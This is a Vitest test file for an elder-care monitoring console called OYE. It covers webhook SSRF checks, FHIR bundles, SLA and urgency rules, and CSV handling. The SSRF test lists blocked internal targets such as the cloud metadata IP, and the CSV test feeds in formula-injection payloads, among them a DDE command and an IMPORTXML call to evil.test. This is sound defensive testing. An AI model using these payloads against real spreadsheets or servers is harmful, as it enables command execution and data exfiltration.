import { readFileSync } from "node:fs";
import { resolve } from "node:path";
import { describe, expect, it } from "vitest";
import {
  buildConsoleCsvExport,
  buildFhirR4Bundle,
  classifyUrgencyTier,
  computeCohortUnitEconomics,
  computeSlaStatus,
  parseSeniorCsv,
  validateWebhookTargetUrl,
  type ConsoleCensusRow,
  type ConsoleCohortSummary,
} from "@/lib/console";
import { isPublicDemoFlagEnabled } from "@/lib/demo-mode";

function makeSenior(overrides: Partial<ConsoleCensusRow> = {}): ConsoleCensusRow {
  return {
    senior_id: "11111111-1111-4111-8111-111111111111",
    name: "Carmen López",
    age: 84,
    phone: "+34678617031",
    neighborhood: "Chamberí",
    family_contact: "Lucía (+34600111222)",
    active: true,
    notes: "",
    is_demo: false,
    key_contact_name: "Rosa (vecina 2.º)",
    key_contact_phone: "+34600445566",
    meds: "Enalapril 10mg",
    appointments: "Centro de Salud Chamberí",
    birthday: "14 de marzo",
    schedule_active: true,
    schedule_call_hour: 11,
    schedule_days: [1, 2, 3, 4, 5, 6, 7],
    schedule_last_run_on: null,
    schedule_last_error: "",
    active_alert_id: null,
    active_alert_status: null,
    active_alert_mood: null,
    active_alert_need: null,
    active_alert_created_at: null,
    active_alert_volunteer_id: null,
    active_alert_volunteer_name: null,
    active_alert_summary: null,
    active_alert_memory_note: null,
    active_alert_signals: null,
    latest_call_id: "22222222-2222-4222-8222-222222222222",
    latest_call_status: "completada",
    latest_call_at: "2026-12-05T10:00:00Z",
    latest_nivel_alerta: "VERDE",
    latest_global_pct: 88,
    latest_duracion_seg: 95,
    latest_headline: "Carmen está animada",
    latest_summary: "Conversación tranquila sin incidencias",
    latest_ucla_score: 4,
    latest_yesavage_score: 1,
    latest_adherencia: "CONFIRMADA",
    latest_vocal_estado: "FLUIDO_ORIENTADO",
    latest_riqueza_lexica: 86,
    latest_palabras_resp: 18,
    latest_latencia_seg: 2.4,
    latest_tendencia: "estable",
    latest_anillo: "NINGUNO",
    latest_cita: "Salí a comprar el pan",
    calls_7d: 5,
    green_7d: 5,
    amber_red_7d: 0,
    avg_global_pct_7d: 88,
    prev_global_pct: 87,
    visits_30d: 0,
    ...overrides,
  };
}

describe("Production Readiness · Webhook SSRF Validation", () => {
  it("rejects non-HTTPS schemes, invalid URLs, and embedded credentials", () => {
    const invalidCases = [
      "",
      "not-a-url",
      "http://hooks.partner-his.es/oye",
      "ftp://hooks.partner-his.es/oye",
      "javascript:alert(1)",
      "https://user:secret@hooks.partner-his.es/oye",
      "https://token@hooks.partner-his.es/oye",
    ];

    for (const candidate of invalidCases) {
      const res = validateWebhookTargetUrl(candidate);
      expect(res.ok, `Expected rejection for ${candidate}`).toBe(false);
    }
  });

  it("rejects localhost, internal/local/arpa domains, numeric/hex hosts, and private IPs", () => {
    const blockedHosts = [
      "https://localhost/webhook",
      "https://api.localhost/webhook",
      "https://metadata.internal/latest",
      "https://printer.local/hook",
      "https://1.0.0.127.in-addr.arpa/hook",
      "https://2130706433/hook",
      "https://0x7f000001/hook",
      "https://0X7F000001/hook",
      "https://127.0.0.1/hook",
      "https://10.0.0.5/hook",
      "https://169.254.169.254/latest/meta-data",
      "https://172.16.0.10/hook",
      "https://192.168.1.50/hook",
      "https://100.64.0.1/hook",
      "https://[::1]/hook",
      "https://[fc00::1]/hook",
      "https://[fe80::1]/hook",
      "https://[::ffff:127.0.0.1]/hook",
      "https://intranet/hook",
    ];

    for (const candidate of blockedHosts) {
      const res = validateWebhookTargetUrl(candidate);
      expect(res.ok, `Expected SSRF block for ${candidate}`).toBe(false);
    }
  });

  it("accepts valid external HTTPS URLs and returns a normalized URL object", () => {
    const res = validateWebhookTargetUrl("  https://HIS.CruzRoja-Madrid.es:8443/fhir/oye?org=chamberi#v1  ");
    expect(res.ok).toBe(true);
    if (res.ok) {
      expect(res.url).toBeInstanceOf(URL);
      expect(res.url.protocol).toBe("https:");
      expect(res.url.hostname).toBe("his.cruzroja-madrid.es");
      expect(res.url.port).toBe("8443");
      expect(res.url.pathname).toBe("/fhir/oye");
      expect(res.url.search).toBe("?org=chamberi");
    }
  });
});

describe("Production Readiness · HL7 FHIR R4 Bundle", () => {
  it("builds a valid Bundle with LOINC UCLA-3 (106418-7, 3..9), GDS-5 (48545-8, 0..5), and non-empty participant references", () => {
    const senior = makeSenior({
      senior_id: "33333333-3333-4333-8333-333333333333",
      latest_ucla_score: 7,
      latest_yesavage_score: 4,
      latest_global_pct: 62,
      latest_riqueza_lexica: 74,
      latest_nivel_alerta: "AMARILLO",
    });

    const bundle = buildFhirR4Bundle(senior);
    expect(bundle.resourceType).toBe("Bundle");
    expect(bundle.type).toBe("collection");
    expect(bundle.meta.profile).toContain("https://hl7.org/fhir/R4/bundle.html");

    const resources = bundle.entry.map((e) => e["resource"] as Record<string, unknown>);
    const expectedRef = `Patient/${senior.senior_id}`;

    const patient = resources.find((r) => r["resourceType"] === "Patient");
    expect(patient).toBeDefined();
    expect(patient?.["id"]).toBe(senior.senior_id);

    const risk = resources.find((r) => r["resourceType"] === "RiskAssessment");
    expect(risk).toBeDefined();
    expect((risk?.["subject"] as { reference?: string })?.reference).toBe(expectedRef);
    expect((risk?.["subject"] as { reference?: string })?.reference?.length).toBeGreaterThan("Patient/".length);

    const observations = resources.filter((r) => r["resourceType"] === "Observation");
    for (const obs of observations) {
      const ref = (obs["subject"] as { reference?: string } | undefined)?.reference;
      expect(ref).toBe(expectedRef);
      expect(ref?.trim()).not.toBe("");
    }

    const uclaObs = observations.find((obs) => {
      const codings = (obs["code"] as { coding?: Array<{ system?: string; code?: string }> })?.coding ?? [];
      return codings.some((c) => c.system === "https://loinc.org" && c.code === "106418-7");
    });
    expect(uclaObs).toBeDefined();
    expect(uclaObs?.["valueInteger"]).toBe(7);
    expect(Number(uclaObs?.["valueInteger"])).toBeGreaterThanOrEqual(3);
    expect(Number(uclaObs?.["valueInteger"])).toBeLessThanOrEqual(9);

    const gdsObs = observations.find((obs) => {
      const codings = (obs["code"] as { coding?: Array<{ system?: string; code?: string }> })?.coding ?? [];
      return codings.some((c) => c.system === "https://loinc.org" && c.code === "48545-8");
    });
    expect(gdsObs).toBeDefined();
    expect(gdsObs?.["valueInteger"]).toBe(4);
    expect(Number(gdsObs?.["valueInteger"])).toBeGreaterThanOrEqual(0);
    expect(Number(gdsObs?.["valueInteger"])).toBeLessThanOrEqual(5);
  });

  it("supports UCLA-3 boundary (3..9) and GDS-5 boundary (0..5) and omits null observations", () => {
    const minBundle = buildFhirR4Bundle(
      makeSenior({
        latest_ucla_score: 3,
        latest_yesavage_score: 0,
        latest_global_pct: null,
        latest_riqueza_lexica: null,
      })
    );
    const minResources = minBundle.entry.map((e) => e["resource"] as Record<string, unknown>);
    const minObs = minResources.filter((r) => r["resourceType"] === "Observation");
    expect(minObs).toHaveLength(2);
    expect(minObs[0]?.["valueInteger"]).toBe(3);
    expect(minObs[1]?.["valueInteger"]).toBe(0);

    const maxBundle = buildFhirR4Bundle(
      makeSenior({
        latest_ucla_score: 9,
        latest_yesavage_score: 5,
        latest_global_pct: null,
        latest_riqueza_lexica: null,
      })
    );
    const maxObs = maxBundle.entry
      .map((e) => e["resource"] as Record<string, unknown>)
      .filter((r) => r["resourceType"] === "Observation");
    expect(maxObs[0]?.["valueInteger"]).toBe(9);
    expect(maxObs[1]?.["valueInteger"]).toBe(5);
  });
});

describe("Production Readiness · Unit Economics, Triage & SLA Boundaries", () => {
  it("computes cohort unit economics accurately with summary or override", () => {
    const summary: ConsoleCohortSummary = {
      total_seniors: 250,
      active_schedules: 240,
      paused_schedules: 10,
      open_alerts: 4,
      no_answer_open: 1,
      dispatched_active: 2,
      calls_30d: 7000,
      green_calls_30d: 6000,
      filter_green_pct: 86,
      visits_30d: 180,
      avg_dispatch_min: 16,
      avg_global_pct_30d: 85,
      avg_ucla_30d: 3.4,
      avg_yesavage_30d: 0.8,
      med_confirmed_30d: 5800,
      med_evaluated_30d: 6000,
      avg_riqueza_lexica_30d: 84,
      silent_deterioration_count: 3,
    };

    const econ = computeCohortUnitEconomics(summary);
    expect(econ.seniors).toBe(250);
    expect(econ.monthlyB2bRevEur).toBe(3450); // 250 * 13.8
    expect(econ.optimizedMonthlyCostMidEur).toBe(2125); // 250 * 8.5
    expect(econ.scaleMonthlyCostMidEur).toBe(1137.5); // 250 * 4.55
    expect(econ.unoptimizedCostMidEur).toBe(4687.5); // 250 * 18.75
    expect(econ.savedHumanHours).toBe(1200); // (6000 * 12) / 60

    const overridden = computeCohortUnitEconomics(null, 10);
    expect(overridden.seniors).toBe(10);
    expect(overridden.monthlyB2bRevEur).toBe(138);
    expect(overridden.savedHumanHours).toBe(0);
  });

  it("enforces exact SLA boundaries at 15m (no_contesta), 30m (warning_30 amber), and 60m (critical_60)", () => {
    const now = Date.parse("2026-12-05T12:00:00Z");

    expect(computeSlaStatus(null, null, now)).toEqual({
      elapsedMin: 0,
      label: "Sin cola activa",
      level: "normal",
      protocolHint: "",
    });

    // 29 min normal mood -> still normal
    const min29 = computeSlaStatus("2026-12-05T11:31:00Z", "bajo", now);
    expect(min29.elapsedMin).toBe(29);
    expect(min29.level).toBe("normal");

    // 30 min exact -> warning_30 (amber)
    const min30 = computeSlaStatus("2026-12-05T11:30:00Z", "bajo", now);
    expect(min30.elapsedMin).toBe(30);
    expect(min30.level).toBe("warning_30");

    // 59 min -> still warning_30
    const min59 = computeSlaStatus("2026-12-05T11:01:00Z", "bajo", now);
    expect(min59.elapsedMin).toBe(59);
    expect(min59.level).toBe("warning_30");

    // 60 min exact -> critical_60 SLA breach
    const min60 = computeSlaStatus("2026-12-05T11:00:00Z", "bajo", now);
    expect(min60.elapsedMin).toBe(60);
    expect(min60.level).toBe("critical_60");
    expect(min60.label).toBe("1 h 0 min");

    // no_contesta escalates at 15m to warning_30 and at 60m to key-holder protocol
    expect(computeSlaStatus("2026-12-05T11:46:00Z", "no_contesta", now).level).toBe("normal");
    expect(computeSlaStatus("2026-12-05T11:45:00Z", "no_contesta", now).level).toBe("warning_30");
    const nc60 = computeSlaStatus("2026-12-05T11:00:00Z", "no_contesta", now);
    expect(nc60.level).toBe("critical_60");
    expect(nc60.protocolHint).toContain("llave");
  });

  it("enforces classifyUrgencyTier silent drop >=15 pts, SLA 30m escalation, and UCLA >=6 preventive boundaries", () => {
    const now = Date.parse("2026-12-05T12:00:00Z");

    // -14 pts stays green (below 15-pt threshold)
    const drop14 = classifyUrgencyTier(
      makeSenior({ latest_nivel_alerta: "VERDE", latest_global_pct: 76, prev_global_pct: 90, latest_ucla_score: 4 }),
      now
    );
    expect(drop14.silentDropDelta).toBe(-14);
    expect(drop14.tier).toBe("green");

    // -15 pts exact triggers preventive silent deterioration
    const drop15 = classifyUrgencyTier(
      makeSenior({ latest_nivel_alerta: "VERDE", latest_global_pct: 75, prev_global_pct: 90, latest_ucla_score: 4 }),
      now
    );
    expect(drop15.silentDropDelta).toBe(-15);
    expect(drop15.tier).toBe("preventive");
    expect(drop15.label).toBe("Caída -15 pts");

    // Open alert at 29m is preventive; at 30m escalates to critical
    const open29 = classifyUrgencyTier(
      makeSenior({
        active_alert_status: "open",
        active_alert_mood: "bajo",
        active_alert_created_at: "2026-12-05T11:31:00Z",
      }),
      now
    );
    expect(open29.tier).toBe("preventive");

    const open30 = classifyUrgencyTier(
      makeSenior({
        active_alert_status: "open",
        active_alert_mood: "bajo",
        active_alert_created_at: "2026-12-05T11:30:00Z",
      }),
      now
    );
    expect(open30.tier).toBe("critical");
    expect(open30.label).toBe("SLA > 30 min");

    // UCLA-3 >= 6 escalates to preventive even when call level is VERDE
    const ucla6 = classifyUrgencyTier(makeSenior({ latest_ucla_score: 6, latest_nivel_alerta: "VERDE" }), now);
    expect(ucla6.tier).toBe("preventive");

    // No latest call -> pending
    const pending = classifyUrgencyTier(makeSenior({ latest_call_status: null, latest_nivel_alerta: null }), now);
    expect(pending.tier).toBe("pending");
  });
});

describe("Production Readiness · CSV Parsing & Formula-Injection Escaping", () => {
  it("parses semicolon/comma/BOM CSVs and reports invalid ages and missing names", () => {
    const empty = parseSeniorCsv("   ");
    expect(empty.rows).toHaveLength(0);
    expect(empty.warnings.length).toBeGreaterThan(0);

    const raw = [
      "\uFEFFnombre,edad,telefono,barrio,llave",
      '"Carmen ""La Reina""",84,+34600111222,Chamberí,Rosa',
      "Antonio Ruiz,19,+34600222333,Tetuán,Portería",
      ",80,+34600333444,Retiro,Hija",
    ].join("\n");

    const parsed = parseSeniorCsv(raw);
    expect(parsed.rows).toHaveLength(2);
    expect(parsed.rows[0]).toMatchObject({
      name: 'Carmen "La Reina"',
      age: 84,
      phone: "+34600111222",
      neighborhood: "Chamberí",
      key_contact_name: "Rosa",
    });
    expect(parsed.rows[1]?.age).toBeNull();
    expect(parsed.warnings).toHaveLength(2);
  });

  it("escapes =, +, -, @ (including leading-whitespace prefixes) and preserves UTF-8 BOM in export", () => {
    const csv = buildConsoleCsvExport([
      makeSenior({
        name: "=CMD|' /C calc'!A0",
        neighborhood: "+SUM(A1:A2)",
        phone: "-2+3",
        key_contact_name: "@IMPORTXML(\"https://evil.test\",\"//a\")",
        latest_cita: "  =1+1; paseo",
      }),
    ]);

    expect(csv.startsWith("\uFEFF")).toBe(true);
    const lines = csv.slice(1).split("\r\n");
    expect(lines).toHaveLength(2);

    const dataRow = lines[1] ?? "";
    expect(dataRow).toContain("'=CMD|' /C calc'!A0");
    expect(dataRow).toContain("'+SUM(A1:A2)");
    expect(dataRow).toContain("'-2+3");
    expect(dataRow).toContain("'@IMPORTXML");
    expect(dataRow).toContain('"\'  =1+1; paseo"');
    expect(dataRow).not.toMatch(/(^|,)\s*[=+\-@]/);
  });
});

describe("Production Readiness · Public Demo Environment Gate", () => {
  it("evaluates VITE_ENABLE_PUBLIC_DEMO flag exhaustively", () => {
    expect(isPublicDemoFlagEnabled("false")).toBe(false);
    expect(isPublicDemoFlagEnabled("FALSE")).toBe(false);
    expect(isPublicDemoFlagEnabled("False")).toBe(false);
    expect(isPublicDemoFlagEnabled("  false  ")).toBe(false);
    expect(isPublicDemoFlagEnabled("0")).toBe(false);
    expect(isPublicDemoFlagEnabled("off")).toBe(false);
    expect(isPublicDemoFlagEnabled("OFF")).toBe(false);
    expect(isPublicDemoFlagEnabled("no")).toBe(false);
    expect(isPublicDemoFlagEnabled("NO")).toBe(false);

    expect(isPublicDemoFlagEnabled("true")).toBe(true);
    expect(isPublicDemoFlagEnabled("TRUE")).toBe(true);
    expect(isPublicDemoFlagEnabled("1")).toBe(true);
    expect(isPublicDemoFlagEnabled(undefined)).toBe(true);
    expect(isPublicDemoFlagEnabled("")).toBe(true);
    expect(isPublicDemoFlagEnabled("   ")).toBe(true);
  });
});

describe("Design System & Accessibility Invariants", () => {
  it("maintains valid design-tokens.json, DESIGN.md, and reduced-motion/focus-visible styles", () => {
    const root = resolve(process.cwd());
    const designMd = readFileSync(resolve(root, "DESIGN.md"), "utf8");
    const tokens = JSON.parse(readFileSync(resolve(root, "design-tokens.json"), "utf8"));
    const stylesCss = readFileSync(resolve(root, "src/styles.css"), "utf8");

    expect(designMd).toContain("WCAG 2.2 AA");
    expect(tokens.brand).toBe("OYE");
    expect(tokens.accessibility.minTouchTargetPx).toBeGreaterThanOrEqual(44);
    expect(stylesCss).toContain("prefers-reduced-motion: reduce");
    expect(stylesCss).toContain(":focus-visible");
    expect(stylesCss).not.toContain("transition: all");
  });

  it("avoids transition-all across polished UI components and routes", () => {
    const root = resolve(process.cwd());
    const checkedFiles = [
      "src/components/oye.tsx",
      "src/components/auto-call.tsx",
      "src/components/console/risk-radar-card.tsx",
      "src/components/enterprise/cohort-roi-simulator.tsx",
      "src/components/longitudinal-trend.tsx",
      "src/routes/bienvenida.tsx",
      "src/routes/_authenticated/index.tsx",
    ];
    for (const rel of checkedFiles) {
      const content = readFileSync(resolve(root, rel), "utf8");
      expect(content, `${rel} should not use transition-all`).not.toContain("transition-all");
    }
  });
});
